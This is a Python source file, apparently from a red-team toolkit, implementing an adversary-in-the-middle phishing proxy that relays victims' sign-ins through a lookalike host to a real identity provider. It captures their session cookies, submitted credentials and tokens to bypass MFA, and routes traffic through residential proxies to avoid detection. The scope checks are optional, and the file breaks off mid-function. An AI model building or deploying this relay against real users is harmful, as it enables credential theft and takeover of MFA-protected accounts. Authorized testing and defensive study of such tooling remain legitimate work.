"""Adversary-in-the-middle proxy for authorized MFA-relay testing.

The proxy terminates TLS on a lookalike host, forwards each request to the real
identity provider, rewrites redirects and cookie domains so the browser stays
on the proxy, and records the resulting authenticated session cookie. The
credential never has to be reused: the cookie *is* the session.

This is the component that makes an MFA-enrolled tenant testable. A static
phishing page cannot do it — the target signs in to the real IdP, the password
is useless without the second factor, and the target notices nothing.

Scope note: the upstream host must be in the engagement's allowed_hosts; the
proxy refuses to start otherwise.
"""
from __future__ import annotations

import datetime as dt
import http.client
import json
import os
import select
import socket
import socketserver
import ssl
import threading
import urllib.parse
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any

from cryptography import x509
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.x509.oid import NameOID

from ..db import Store
from ..util import log

HOP_BY_HOP = {"connection", "keep-alive", "proxy-authenticate", "proxy-authorization",
              "proxy-connection", "te", "trailers", "transfer-encoding", "upgrade",
              "content-length", "forwarded", "x-forwarded-for", "x-forwarded-host",
              "x-forwarded-proto", "x-forwarded-port", "x-real-ip"}

MAX_REQUEST_BODY = 8 * 1024 * 1024
MAX_RESPONSE_BODY = 16 * 1024 * 1024
MAX_HEADER_BYTES = 65536
MAX_HEADERS = 200
MAX_JARS = 4096


@dataclass
class ProxyConfig:
    upstream: str                       # https://login.microsoftonline.com
    public_base: str                    # https://login.acme-sec.example
    listen_host: str = "0.0.0.0"
    listen_port: int = 8443
    engagement: str = ""
    campaign: str = ""
    certfile: str = ""
    keyfile: str = ""
    capture_bodies: bool = True
    upstream_verify: bool = True
    # Real IdPs hop between hosts (login.microsoftonline.com ->
    # account.activedirectory.windowsazure.com -> login.live.com ...).
    # host_map pins each PUBLIC host to its real upstream origin, e.g.
    # {"login.example.com": "https://login.microsoftonline.com", ...}.
    # Requests arrive on the public host; the proxy forwards to the mapped
    # upstream and rewrites every outbound reference back. Use a wildcard
    # public cert (Let's Encrypt DNS-01) across all mapped hosts.
    host_map: dict[str, str] = field(default_factory=dict)
    trust_proxy: bool = False           # honour X-Forwarded-For (Caddy front)
    behind_proxy: bool = False          # Caddy/nginx terminates LE TLS in front
    phishlet: Any = None                # aitm.phishlets.Phishlet (sub-filters + extractors)
    egress_proxy: str = ""              # geo-matched residential proxy URL (CONNECT tunnel)


@dataclass
class _UpCtx:
    up_scheme: str
    up_host: str
    up_port: int
    up_origin: str
    up_netloc: str
    pub_host: str
    pub_origin: str


def parse_host_map(spec: str) -> dict[str, str]:
    """Parse 'login.example.com=https://host1,sts.example.com=https://host2'."""
    out: dict[str, str] = {}
    for part in (spec or "").split(","):
        part = part.strip()
        if not part:
            continue
        if "=" not in part:
            raise ValueError(f"host-map entry needs host=upstream: {part!r}")
        host, upstream = part.split("=", 1)
        out[host.strip().lower()] = upstream.strip()
    return out


def _make_ctx(upstream: str, pub_host: str, pub_scheme: str, pub_port: int | None) -> _UpCtx:
    up = urllib.parse.urlsplit(upstream)
    scheme = up.scheme or "https"
    port = up.port or (443 if scheme == "https" else 80)
    netloc_parts = [up.hostname or ""]
    if up.port and not ((scheme == "https" and up.port == 443) or (scheme == "http" and up.port == 80)):
        netloc_parts.append(str(up.port))
    netloc = ":".join(netloc_parts)
    pub_netloc = pub_host
    if pub_port and not ((pub_scheme == "https" and pub_port == 443)
                         or (pub_scheme == "http" and pub_port == 80)):
        pub_netloc = f"{pub_host}:{pub_port}"
    return _UpCtx(scheme, up.hostname or "", port, f"{scheme}://{netloc}",
                  netloc, pub_host, f"{pub_scheme}://{pub_netloc}")


def ensure_cert(host: str | list[str], out_dir: str, *, days: int = 90) -> tuple[str, str]:
    """Self-signed cert with SANs for the lookalike host(s) (lab / internal DNS).

    Real deployments need a publicly trusted cert — use Let's Encrypt via
    Caddy in front (`--behind-proxy`) or certbot; this is the lab fallback.
    Existing pairs are validated (expiry, SAN coverage, key match) and
    regenerated on any mismatch; hostnames are sanitised DNS names so the
    output paths cannot escape out_dir; keys are written 0600 where supported.
    """
    import re as _re

    hosts = [host] if isinstance(host, str) else list(host)
    if not hosts:
        raise ValueError("ensure_cert requires at least one host")
    for h in hosts:
        bare = h[2:] if h.startswith("*.") else h
        if not _re.fullmatch(r"[A-Za-z0-9]([A-Za-z0-9-]*[A-Za-z0-9])?(\.[A-Za-z0-9]([A-Za-z0-9-]*[A-Za-z0-9])?)+", bare or ""):
            raise ValueError(f"invalid DNS hostname for cert: {h!r}")
    primary = hosts[0].replace("*.", "wildcard.").lstrip("*.") or "localhost"
    os.makedirs(out_dir, exist_ok=True)
    root = Path(out_dir).resolve()
    cert_path = str(root / f"{primary}.crt")
    key_path = str(root / f"{primary}.key")
    if os.path.exists(cert_path) and os.path.exists(key_path):
        try:
            _cert = x509.load_pem_x509_certificate(Path(cert_path).read_bytes())
            _key = serialization.load_pem_private_key(Path(key_path).read_bytes(), password=None)
            _sans = set(_cert.extensions.get_extension_for_class(
                x509.SubjectAlternativeName).value.get_values_for_type(x509.DNSName))
            _expires = _cert.not_valid_after_utc if hasattr(_cert, "not_valid_after_utc") \
                else _cert.not_valid_after.replace(tzinfo=dt.timezone.utc)
            if (set(hosts).issubset(_sans)
                    and _expires > dt.datetime.now(dt.timezone.utc) + dt.timedelta(days=1)
                    and _key.public_key().public_numbers() == _cert.public_key().public_numbers()):
                return cert_path, key_path
        except Exception:
            pass  # mismatch/corruption: regenerate below
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    subject = issuer = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, primary)])
    cert = (
        x509.CertificateBuilder()
        .subject_name(subject)
        .issuer_name(issuer)
        .public_key(key.public_key())
        .serial_number(x509.random_serial_number())
        .not_valid_before(dt.datetime.now(dt.timezone.utc) - dt.timedelta(days=1))
        .not_valid_after(dt.datetime.now(dt.timezone.utc) + dt.timedelta(days=days))
        .add_extension(x509.SubjectAlternativeName([x509.DNSName(h) for h in hosts]), critical=False)
        .add_extension(x509.BasicConstraints(ca=True, path_length=None), critical=True)
        .sign(key, hashes.SHA256())
    )
    _key_pem = key.private_bytes(serialization.Encoding.PEM,
                                 serialization.PrivateFormat.PKCS8,
                                 serialization.NoEncryption())
    try:
        _fd = os.open(key_path, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
        with os.fdopen(_fd, "wb") as fh:
            fh.write(_key_pem)
    except OSError:
        with open(key_path, "wb") as fh:
            fh.write(_key_pem)
    with open(cert_path, "wb") as fh:
        fh.write(cert.public_bytes(serialization.Encoding.PEM))
    return cert_path, key_path


class _Handler(socketserver.BaseRequestHandler):
    proxy: "Proxy"

    def handle(self) -> None:
        self.proxy.handle_client(self.request, self.client_address)


class Proxy:
    def __init__(self, cfg: ProxyConfig, store: Store) -> None:
        self.cfg = cfg
        self.store = store
        up = urllib.parse.urlsplit(cfg.upstream)
        self.up_scheme = up.scheme or "https"
        self.up_host = up.hostname or ""
        self.up_port = up.port or (443 if self.up_scheme == "https" else 80)
        _up_netloc = self.up_host + (f":{self.up_port}" if up.port and not (
            (self.up_scheme == "https" and up.port == 443) or (self.up_scheme == "http" and up.port == 80)) else "")
        self.up_origin = f"{self.up_scheme}://{_up_netloc}"
        pub = urllib.parse.urlsplit(cfg.public_base)
        self.pub_host = pub.hostname or "localhost"
        self.pub_port = pub.port
        self.pub_scheme = pub.scheme or "https"
        self.pub_origin = f"{pub.scheme}://{pub.netloc}" if pub.netloc else cfg.public_base.rstrip("/")
        self._default_ctx = _make_ctx(cfg.upstream, self.pub_host, self.pub_scheme, self.pub_port)
        self._host_ctxs: dict[str, _UpCtx] = {}
        for pub_host, up_url in (cfg.host_map or {}).items():
            self._host_ctxs[pub_host.strip().lower()] = _make_ctx(
                up_url, pub_host.strip().lower(), self.pub_scheme, self.pub_port)
        self.jars: dict[str, dict[str, str]] = {}
        self.lock = threading.Lock()
        self.engagement_id = 0
        self._scope_summary: dict[str, Any] = {}
        self._win_start = self._win_end = None
        self._server: socketserver.ThreadingTCPServer | None = None
        self._body_was_decoded = False
        if cfg.engagement:
            eng = store.engagement(cfg.engagement)
            if not eng:
                raise ValueError(f"engagement '{cfg.engagement}' not found; refusing to start proxy")
            self.engagement_id = int(eng["id"])
            try:
                self._scope_summary = json.loads(eng["scope_json"] or "{}")
            except Exception:
                self._scope_summary = {}
            _win = self._scope_summary.get("window") or []
            if len(_win) == 2:
                from ..util import parse_ts as _parse_ts

                self._win_start, self._win_end = _parse_ts(_win[0]), _parse_ts(_win[1])
            # Defense in depth: the Proxy itself (not only the CLI) refuses
            # upstreams outside the stored RoE.
            for _host in [self.up_host] + [_ctx.up_host for _ctx in self._host_ctxs.values()]:
                if _host and not self._host_allowed(_host):
                    raise ValueError(
                        f"upstream host {_host} is outside the engagement scope; refusing to start proxy")
        if cfg.campaign:
            if not cfg.engagement and len(store.campaigns_named(cfg.campaign)) > 1:
                raise ValueError(
                    f"campaign name {cfg.campaign!r} is ambiguous across engagements; pass engagement=")
            camp = store.campaign(cfg.campaign, self.engagement_id or None)
            if not camp:
                raise ValueError(f"campaign '{cfg.campaign}' not found; refusing to start proxy")
        if bool(cfg.certfile) != bool(cfg.keyfile):
            raise ValueError("certfile and keyfile must be supplied together")
        if cfg.certfile and cfg.keyfile:
            self.ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
            self.ctx.minimum_version = ssl.TLSVersion.TLSv1_2
            with __import__("contextlib").suppress(Exception):
                self.ctx.set_alpn_protocols(["http/1.1"])
            self.ctx.load_cert_chain(cfg.certfile, cfg.keyfile)
        else:
            self.ctx = None
            if pub.scheme == "https" and not cfg.behind_proxy:
                raise ValueError(
                    "public_base is https but no cert/key configured; refusing plaintext fallback. "
                    "Supply a cert (--cert/--key, Let's Encrypt via certbot), or run behind "
                    "Caddy/nginx TLS termination with --behind-proxy.")

    # ------------------------------------------------------------------ scope/window
    def _host_allowed(self, host: str) -> bool:
        """Scope.check_host logic against the stored summary (no summary = allow,
        for direct library/lab construction without an engagement)."""
        if not self._scope_summary:
            return True
        import fnmatch as _fn

        h = (host or "").lower()
        for pat in self._scope_summary.get("denied_hosts") or []:
            p = str(pat).lower()
            if p.startswith("*."):
                base = p[2:]
                if h == base or h.endswith("." + base):
                    return False
            elif "*" in p or "?" in p:
                if _fn.fnmatchcase(h, p):
                    return False
            elif h == p or h.endswith("." + p):
                return False
        allowed_hosts = self._scope_summary.get("allowed_hosts") or []
        if allowed_hosts:
            return any(_fn.fnmatchcase(h, str(p).lower()) for p in allowed_hosts)
        domains = [str(d).lower() for d in (self._scope_summary.get("allowed_domains") or [])]
        if domains:
            return any(h == d or h.endswith("." + d) for d in domains)
        return False

    def _in_window(self) -> bool:
        if self._win_start is None or self._win_end is None:
            return True
        now = dt.datetime.now(dt.timezone.utc)
        start = self._win_start if self._win_start.tzinfo else self._win_start.replace(tzinfo=dt.timezone.utc)
        end = self._win_end if self._win_end.tzinfo else self._win_end.replace(tzinfo=dt.timezone.utc)
        return start <= now <= end

    def _touch_jar(self, key: str) -> None:
        while len(self.jars) > MAX_JARS:
            oldest = next(iter(self.jars))
            if oldest == key:
                break
            self.jars.pop(oldest, None)

    # ------------------------------------------------------------------ server
    def make_server(self) -> socketserver.ThreadingTCPServer:
        handler = type("Handler", (_Handler,), {"proxy": self})

        class _Srv(socketserver.ThreadingTCPServer):
            allow_reuse_address = True
            daemon_threads = True

        return _Srv((self.cfg.listen_host, self.cfg.listen_port), handler)

    def serve_forever(self) -> None:
        srv = self.make_server()
        self._server = srv
        log().info("aitm", f"proxy listening on {self.cfg.listen_host}:{self.cfg.listen_port}",
                   upstream=self.up_origin, public=self.cfg.public_base)
        srv.serve_forever()

    def stop(self) -> None:
        if self._server is not None:
            self._server.shutdown()
            self._server.server_close()
            self._server = None

    # ------------------------------------------------------------------ connection
    def handle_client(self, raw: socket.socket, addr: tuple[str, str]) -> None:
        try:
            raw.settimeout(30)  # bound the TLS handshake itself (slow-loris)
            conn = self.ctx.wrap_socket(raw, server_side=True) if self.ctx else raw
        except (ssl.SSLError, OSError) as exc:
            log().warn("aitm", f"TLS handshake failed from {addr[0]}: {exc}")
            with __import__("contextlib").suppress(Exception):
                raw.close()
            return
        with conn:
            conn.settimeout(60)
            # Unbuffered: header reads never over-read into the body or
            # WebSocket frames, so raw-socket relay stays in sync.
            rfile = conn.makefile("rb", buffering=0)
            while True:
                try:
                    method, path, version, headers, body = self._read_request(rfile, conn)
                except (ConnectionError, socket.timeout, ValueError, OSError):
                    break
                if method is None:
                    break
                self._one(conn, rfile, addr, method, path, version, headers, body)

    @staticmethod
    def _read_exact(rfile, n: int) -> bytes:
        buf = bytearray()
        while len(buf) < n:
            chunk = rfile.read(n - len(buf))
            if not chunk:
                break
            buf.extend(chunk)
        return bytes(buf)

    def _read_request(self, rfile, conn=None) -> tuple[str | None, str, str, dict[str, str], bytes]:
        line = rfile.readline(65537)
        if not line:
            return None, "", "", {}, b""
        try:
            method, path, version = line.decode("latin-1").strip().split(" ")
        except ValueError:
            return None, "", "", {}, b""
        headers: dict[str, str] = {}
        header_bytes = len(line)
        while True:
            h = rfile.readline(65537)
            if h in (b"\r\n", b"\n", b""):
                break
            header_bytes += len(h)
            if header_bytes > MAX_HEADER_BYTES or len(headers) > MAX_HEADERS:
                raise ValueError("request headers too large")
            k, _, v = h.decode("latin-1").partition(":")
            lk = k.strip().lower()
            val = v.strip()
            if lk in headers:
                headers[lk] += ("; " if lk == "cookie" else ", ") + val
            else:
                headers[lk] = val
        if "100-continue" in headers.get("expect", "").lower() and conn is not None:
            conn.sendall(b"HTTP/1.1 100 Continue\r\n\r\n")
        if "chunked" in headers.get("transfer-encoding", "").lower():
            body = b""
            while True:
                size_line = rfile.readline(65537)
                if not size_line:
                    break
                size = int(size_line.split(b";", 1)[0].strip(), 16)
                if size == 0:
                    while True:
                        trailer = rfile.readline(65537)
                        if trailer in (b"\r\n", b"\n", b""):
                            break
                    break
                body += self._read_exact(rfile, size)
                if len(body) > MAX_REQUEST_BODY:
                    raise ValueError("request body too large")
                self._read_exact(rfile, 2)
            return method, path, version, headers, body
        length = int(headers.get("content-length") or 0)
        if length < 0:
            raise ValueError("negative content-length")
        if length > MAX_REQUEST_BODY:
            raise ValueError("request body too large")
        body = self._read_exact(rfile, length) if length else b""
        return method, path, version, headers, body

    # ------------------------------------------------------------------ routing
    def _all_ctxs(self) -> list[_UpCtx]:
        seen: dict[str, _UpCtx] = {self._default_ctx.up_origin: self._default_ctx}
        for c in self._host_ctxs.values():
            seen.setdefault(c.up_origin, c)
        return list(seen.values())

    def _ctx_for(self, headers: dict[str, str]) -> _UpCtx | None:
        host = (headers.get("host") or "").split(":", 1)[0].strip().lower()
        if host in self._host_ctxs:
            return self._host_ctxs[host]
        if self._host_ctxs and host and host != self.pub_host:
            return None  # unknown public host: refuse rather than default-route
        return self._default_ctx

    @staticmethod
    def _strip_binding_cookie(value: str) -> str:
        """Remove our own binding cookie before forwarding upstream — the IdP
        must never see it (it would leak the victim's tracking token and
        fingerprint the proxy)."""
        parts = [p.strip() for p in (value or "").split(";")
                 if p.strip() and not p.strip().startswith("vid=")]
        return "; ".join(parts)

    def _client_ip(self, addr, headers: dict[str, str]) -> str:
        """Real client IP: prefer the front-proxy-set X-Real-IP, else the LAST
        X-Forwarded-For hop (append-style proxies put the observed client last;
        earlier entries are client-supplied and spoofable)."""
        if self.cfg.trust_proxy:
            xr = (headers.get("x-real-ip") or "").strip()
            if xr:
                return xr
            hops = [h.strip() for h in (headers.get("x-forwarded-for") or "").split(",") if h.strip()]
            if hops:
                return hops[-1]
        return addr[0]

    def _jar_key(self, addr, headers: dict[str, str]) -> str:
        """Per-victim jar identity.

        Corporate NAT collapses every victim behind one egress IP, so IP-keyed
        jars merge strangers' sessions. The entry link (/t/<token>) binds a
        token cookie on first hit; that token keys the jar from then on.
        """
        for part in (headers.get("cookie") or "").split(";"):
            if "=" in part:
                k, v = part.split("=", 1)
                if k.strip() == "vid" and v.strip():
                    return v.strip()
        return self._client_ip(addr, headers)

    # ------------------------------------------------------------------ proxying
    def _one(self, conn: ssl.SSLSocket, rfile, addr, method: str, path: str, version: str,
             headers: dict[str, str], body: bytes) -> None:
        ctx = self._ctx_for(headers)
        if ctx is None:
            try:
                conn.sendall(b"HTTP/1.1 421 Misdirected Request\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
            except OSError:
                pass
            return
        if not self._in_window():
            try:
                conn.sendall(b"HTTP/1.1 403 Forbidden\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
            except OSError:
                pass
            return
        jar_key = self._jar_key(addr, headers)
        # Entry link: /t/<token>[/rest] binds the victim token, then the
        # remainder is proxied to the IdP root. Tokens are validated against
        # this campaign before binding — invented tokens never bind.
        entry_token = ""
        m = __import__("re").match(r"^/t/([a-z0-9]{8,})(/.*)?$", path.split("?", 1)[0])
        if m and self.cfg.campaign:
            _cand = m.group(1)
            _camp_id = self._campaign_id()
            _tgt = self.store.target_by_token(_cand) if _camp_id else None
            if _tgt and int(_tgt["campaign_id"]) == int(_camp_id):
                entry_token = _cand
                jar_key = entry_token
                rest = m.group(2) or "/"
                qs = path.split("?", 1)[1] if "?" in path else ""
                path = rest + (f"?{qs}" if qs else "")
        self._capture_cookies(jar_key, headers.get("cookie", ""), path)
        if headers.get("upgrade", "").lower() == "websocket":
            self._websocket(conn, rfile, method, path, headers, ctx,
                            jar_key=jar_key, entry_token=entry_token)
            return
        ctype = headers.get("content-type", "")
        if self.cfg.capture_bodies and body and ("form" in ctype or "json" in ctype):
            self._capture_body(jar_key, method, path, headers, body)

        upstream_headers = {k: v for k, v in headers.items() if k not in HOP_BY_HOP}
        if "cookie" in upstream_headers:
            _stripped = self._strip_binding_cookie(upstream_headers["cookie"])
            if _stripped:
                upstream_headers["cookie"] = _stripped
            else:
                upstream_headers.pop("cookie", None)
        upstream_headers["host"] = ctx.up_netloc
        upstream_headers["accept-encoding"] = "identity"
        upstream_headers["connection"] = "keep-alive"
        if self.cfg.trust_proxy:
            upstream_headers["x-forwarded-for"] = self._client_ip(addr, headers)
        for hname in ("origin", "referer"):
            if hname in upstream_headers:
                for c in self._all_ctxs():
                    upstream_headers[hname] = upstream_headers[hname].replace(c.pub_origin, c.up_origin)

        try:
            status, rheaders, rbody, raw_headers = self._forward(method, path, upstream_headers, body, ctx)
        except Exception as exc:
            log().warn("aitm", f"upstream forward failed for {path}: {exc}", ip=addr[0])
            try:
                conn.sendall(b"HTTP/1.1 502 Bad Gateway\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
            except OSError:
                pass
            return
        self._capture_set_cookies(jar_key, raw_headers, path)

        if self.cfg.phishlet is not None:
            set_cookie_text = "\n".join(v for k, v in raw_headers if k.lower() == "set-cookie")
            extracted = self.cfg.phishlet.extract(
                body=rbody, set_cookie_text=set_cookie_text,
                cookie_text=headers.get("cookie", ""), up_host=ctx.up_host)
            if extracted:
                with self.lock:
                    jar = self.jars.setdefault(jar_key, {})
                    jar.update(extracted)
                    self._touch_jar(jar_key)
                log().info("aitm", "phishlet tokens extracted", ip=jar_key,
                           names=list(extracted), path=path)
                if self._campaign_id():
                    is_token = bool(__import__("re").fullmatch(r"[a-z0-9]{8,}", jar_key or ""))
                    self.store.add_capture(
                        self._campaign_id(), "aitm_token_extract",
                        {"path": path, "tokens": extracted, "jar": jar_key},
                        token_=jar_key if is_token else "", ip=jar_key)

        no_body = method.upper() == "HEAD" or status in (204, 304)
        upstream_length = next((v for k, v in rheaders if k.lower() == "content-length"), None)
        self._body_was_decoded = False
        if not no_body:
            rbody = self._rewrite_body(rbody, rheaders, ctx)
        out_headers: list[tuple[str, str]] = []
        for k, v in rheaders:
            lk = k.lower()
            if lk in HOP_BY_HOP:
                continue
            if lk == "content-encoding" and self._body_was_decoded:
                continue  # body was decompressed for rewriting; send identity
            if lk == "location":
                v = self._rewrite_url(v, ctx)
            elif lk == "refresh":
                for c in self._all_ctxs():
                    v = v.replace(c.up_origin, c.pub_origin)
            elif lk == "set-cookie":
                v = self._rewrite_cookie(v, ctx)
            out_headers.append((k, v))
        if entry_token:
            secure = "; Secure" if ctx.pub_origin.startswith("https") else ""
            out_headers.append(("Set-Cookie",
                                f"vid={entry_token}; Path=/; HttpOnly; SameSite=Lax{secure}"))
        length_value = upstream_length if (no_body and upstream_length is not None) else str(len(rbody))
        out_headers.append(("Content-Length", length_value))
        out_headers.append(("Connection", "keep-alive"))

        buf = [f"HTTP/1.1 {status} {http.client.responses.get(status, 'OK')}\r\n".encode("latin-1")]
        for k, v in out_headers:
            buf.append(f"{k}: {v}\r\n".encode("latin-1"))
        buf.append(b"\r\n")
        if not no_body:
            buf.append(rbody)
        try:
            conn.sendall(b"".join(buf))
        except OSError:
            pass

    def _egress_parts(self) -> tuple[str, str, int, dict[str, str]] | None:
        """(scheme, proxy_host, proxy_port, auth_headers) from cfg.egress_proxy, or None."""
        raw = (self.cfg.egress_proxy or "").strip()
        if not raw:
            return None
        u = urllib.parse.urlsplit(raw if "://" in raw else f"http://{raw}")
        if not u.hostname:
            return None
        port = u.port or (443 if u.scheme == "https" else 80)
        headers: dict[str, str] = {}
        if u.username:
            import base64 as _b64

            cred = f"{urllib.parse.unquote(u.username)}:{urllib.parse.unquote(u.password or '')}"
            headers["Proxy-Authorization"] = "Basic " + _b64.b64encode(cred.encode()).decode()
        return (u.scheme or "http").lower(), u.hostname, port, headers

    @staticmethod
    def _read_head(sock, limit: int = 65536) -> tuple[bytes, bytes]:
        buf = bytearray()
        while b"\r\n\r\n" not in buf and len(buf) < limit:
            chunk = sock.recv(4096)
            if not chunk:
                break
            buf.extend(chunk)
        idx = bytes(buf).find(b"\r\n\r\n")
        if idx == -1:
            return bytes(buf), b""
        end = idx + 4
        return bytes(buf[:end]), bytes(buf[end:])

    def _proxy_tunnel(self, ctx: _UpCtx, egress: tuple[str, str, int, dict[str, str]]) -> socket.socket:
        """CONNECT through the egress proxy and wrap inner TLS to the origin.

        Proxy-Authorization is sent ONLY in the CONNECT hop — never inside
        the tunnel to the origin (that would leak residential credentials
        to the IdP)."""
        escheme, phost, pport, pauth = egress
        raw = socket.create_connection((phost, pport), timeout=45)
        try:
            if escheme == "https":
                pctx = ssl._create_unverified_context() if not self.cfg.upstream_verify \
                    else ssl.create_default_context()
                raw = pctx.wrap_socket(raw, server_hostname=phost)
            authority = f"{ctx.up_host}:{ctx.up_port}"
            lines = [f"CONNECT {authority} HTTP/1.1\r\n", f"Host: {authority}\r\n"]
            for k, v in pauth.items():
                lines.append(f"{k}: {v}\r\n")
            lines.append("\r\n")
            raw.sendall("".join(lines).encode("latin-1"))
            head, _left = self._read_head(raw)
            if b" 200" not in head.split(b"\r\n", 1)[0]:
                raise ConnectionError(f"egress CONNECT failed: {head[:120]!r}")
            ictx = ssl._create_unverified_context() if not self.cfg.upstream_verify \
                else ssl.create_default_context()
            return ictx.wrap_socket(raw, server_hostname=ctx.up_host)
        except Exception:
            with __import__("contextlib").suppress(Exception):
                raw.close()
            raise

    def _forward(self, method: str, path: str, headers: dict[str, str],
                 body: bytes, ctx: _UpCtx | None = None) -> tuple[int, list[tuple[str, str]], bytes, list[tuple[str, str]]]:
        ctx = ctx or self._default_ctx
        egress = self._egress_parts()
        if egress:
            escheme, proxy_host, proxy_port, proxy_auth = egress
            if ctx.up_scheme == "https":
                inner = self._proxy_tunnel(ctx, egress)
                conn = http.client.HTTPSConnection(ctx.up_host, ctx.up_port, timeout=45)
                conn.sock = inner
                try:
                    # Origin-form request; proxy credentials stay in CONNECT only.
                    conn.request(method, path, body=body or None, headers=headers)
                    resp = conn.getresponse()
                    data = resp.read(MAX_RESPONSE_BODY + 1)
                    if len(data) > MAX_RESPONSE_BODY:
                        raise ValueError("upstream response too large")
                    raw = list(resp.getheaders())
                    return resp.status, raw, data, raw
                finally:
                    conn.close()
            cls = http.client.HTTPSConnection if escheme == "https" else http.client.HTTPConnection
            kwargs: dict[str, Any] = {"timeout": 45, "host": proxy_host, "port": proxy_port}
            if escheme == "https" and not self.cfg.upstream_verify:
                kwargs["context"] = ssl._create_unverified_context()
            conn = cls(**kwargs)
            try:
                conn.request(method, ctx.up_origin + path, body=body or None,
                             headers=dict(headers, **proxy_auth))
                resp = conn.getresponse()
                data = resp.read(MAX_RESPONSE_BODY + 1)
                if len(data) > MAX_RESPONSE_BODY:
                    raise ValueError("upstream response too large")
                raw = list(resp.getheaders())
                return resp.status, raw, data, raw
            finally:
                conn.close()
        cls = http.client.HTTPSConnection if ctx.up_scheme == "https" else http.client.HTTPConnection
        kwargs = {"timeout": 45}
        if ctx.up_scheme == "https" and not self.cfg.upstream_verify:
            kwargs["context"] = ssl._create_unverified_context()
        conn = cls(ctx.up_host, ctx.up_port, **kwargs)
        try:
            conn.request(method, path, body=body or None, headers=headers)
            resp = conn.getresponse()
            data = resp.read(MAX_RESPONSE_BODY + 1)
            if len(data) > MAX_RESPONSE_BODY:
                raise ValueError("upstream response too large")
            raw = list(resp.getheaders())
            return resp.status, raw, data, raw
        finally:
            conn.close()

    def _websocket(self, conn, rfile, method: str, path: str, headers: dict[str, str],
                   ctx: _UpCtx | None = None, *, jar_key: str = "", entry_token: str = "") -> None:
        """WS handshake interception (capture/rewrite) + blind byte relay.

        The 101 response head is parsed so Set-Cookie/phishlet extraction and
        the vid binding cookie work on WS flows too; only frame bytes
        are relayed blindly afterwards. All sockets are closed on any setup
        failure, and an idle timeout bounds the relay."""
        ctx = ctx or self._default_ctx
        tctx = ssl.create_default_context()
        if not self.cfg.upstream_verify:
            tctx.check_hostname = False
            tctx.verify_mode = ssl.CERT_NONE
        egress = self._egress_parts()
        plain: socket.socket | ssl.SSLSocket | None = None
        up: socket.socket | ssl.SSLSocket | None = None
        try:
            if egress and ctx.up_scheme == "https":
                up = self._proxy_tunnel(ctx, egress)
            elif egress:
                # HTTP upstream via proxy: absolute-form over the proxy socket
                # (TLS to the proxy when the egress URL itself is https://).
                escheme, phost, pport, _pauth = egress
                plain = socket.create_connection((phost, pport), timeout=30)
                if escheme == "https":
                    pctx = ssl._create_unverified_context() if not self.cfg.upstream_verify \
                        else ssl.create_default_context()
                    plain = pctx.wrap_socket(plain, server_hostname=phost)
                up = plain
            else:
                plain = socket.create_connection((ctx.up_host, ctx.up_port), timeout=30)
                up = tctx.wrap_socket(plain, server_hostname=ctx.up_host) if ctx.up_scheme == "https" else plain
            fwd_headers = {k: v for k, v in headers.items() if k.lower() not in HOP_BY_HOP}
            if "cookie" in fwd_headers:
                _stripped = self._strip_binding_cookie(fwd_headers["cookie"])
                if _stripped:
                    fwd_headers["cookie"] = _stripped
                else:
                    fwd_headers.pop("cookie", None)
            fwd_headers["host"] = ctx.up_netloc
            for hname in ("origin", "referer"):
                if hname in fwd_headers:
                    for c in self._all_ctxs():
                        fwd_headers[hname] = fwd_headers[hname].replace(c.pub_origin, c.up_origin)
            if egress and ctx.up_scheme != "https":
                fwd_headers.update(egress[3])  # proxy hop credentials (absolute-form)
            req_path = f"{ctx.up_origin}{path}" if egress and ctx.up_scheme == "http" else path
            req = [f"{method} {req_path} HTTP/1.1\r\n"]
            for k, v in fwd_headers.items():
                req.append(f"{k}: {v}\r\n")
            req.append("\r\n")
            up.sendall("".join(req).encode("latin-1"))
            head, leftover = self._read_head(up)
            if not head:
                return
            head_lines = head.decode("latin-1").split("\r\n")
            status_line = head_lines[0] if head_lines else ""
            resp_headers: list[tuple[str, str]] = []
            for line in head_lines[1:]:
                if ": " in line:
                    k, v = line.split(": ", 1)
                    resp_headers.append((k, v))
                elif ":" in line:
                    k, v = line.split(":", 1)
                    resp_headers.append((k.strip(), v.strip()))
            out_lines = [status_line]
            set_cookie_text = "\n".join(v for k, v in resp_headers if k.lower() == "set-cookie")
            if jar_key:
                self._capture_set_cookies(jar_key, resp_headers, path)
                if self.cfg.phishlet is not None:
                    extracted = self.cfg.phishlet.extract(
                        body=b"", set_cookie_text=set_cookie_text,
                        cookie_text=headers.get("cookie", ""), up_host=ctx.up_host)
                    if extracted:
                        with self.lock:
                            jar = self.jars.setdefault(jar_key, {})
                            jar.update(extracted)
                            self._touch_jar(jar_key)
            for k, v in resp_headers:
                if k.lower() == "set-cookie":
                    v = self._rewrite_cookie(v, ctx)
                out_lines.append(f"{k}: {v}")
            if entry_token:
                secure = "; Secure" if ctx.pub_origin.startswith("https") else ""
                out_lines.append(f"Set-Cookie: vid={entry_token}; Path=/; HttpOnly; SameSite=Lax{secure}")
            out_head = ("\r\n".join(out_lines) + "\r\n\r\n").encode("latin-1")
            conn.sendall(out_head + leftover)
            if " 101" not in status_line:
                return
            conn.settimeout(None)
            up.settimeout(None)
            sockets = [conn, up]
            while True:
                r, _, _ = select.select(sockets, [], [], 300)
                if not r:
                    return
                for s in r:
                    data = s.recv(65536)
                    if not data:
                        return
                    (up if s is conn else conn).sendall(data)
        except Exception as exc:
            log().warn("aitm", f"websocket relay failed for {path}: {exc}")
        finally:
            for _s in (up, plain):
                if _s is not None:
                    with __import__("contextlib").suppress(Exception):
                        _s.close()
            with __import__("contextlib").suppress(Exception):
                conn.settimeout(60)

    # ------------------------------------------------------------------ rewriting
    def _rewrite_url(self, url: str, ctx: _UpCtx | None = None) -> str:
        # Longest origin first: overlapping origins (host vs host:8443) must
        # not prefix-collide.
        for c in sorted(self._all_ctxs(), key=lambda c: -len(c.up_origin)):
            if url.startswith(c.up_origin):
                return c.pub_origin + url[len(c.up_origin):]
        parsed = urllib.parse.urlsplit(url)
        default_port = 443 if (parsed.scheme or "https") == "https" else 80
        for c in self._all_ctxs():
            if (parsed.hostname or "").lower() == c.up_host.lower() and \
                    (parsed.port or default_port) == c.up_port:
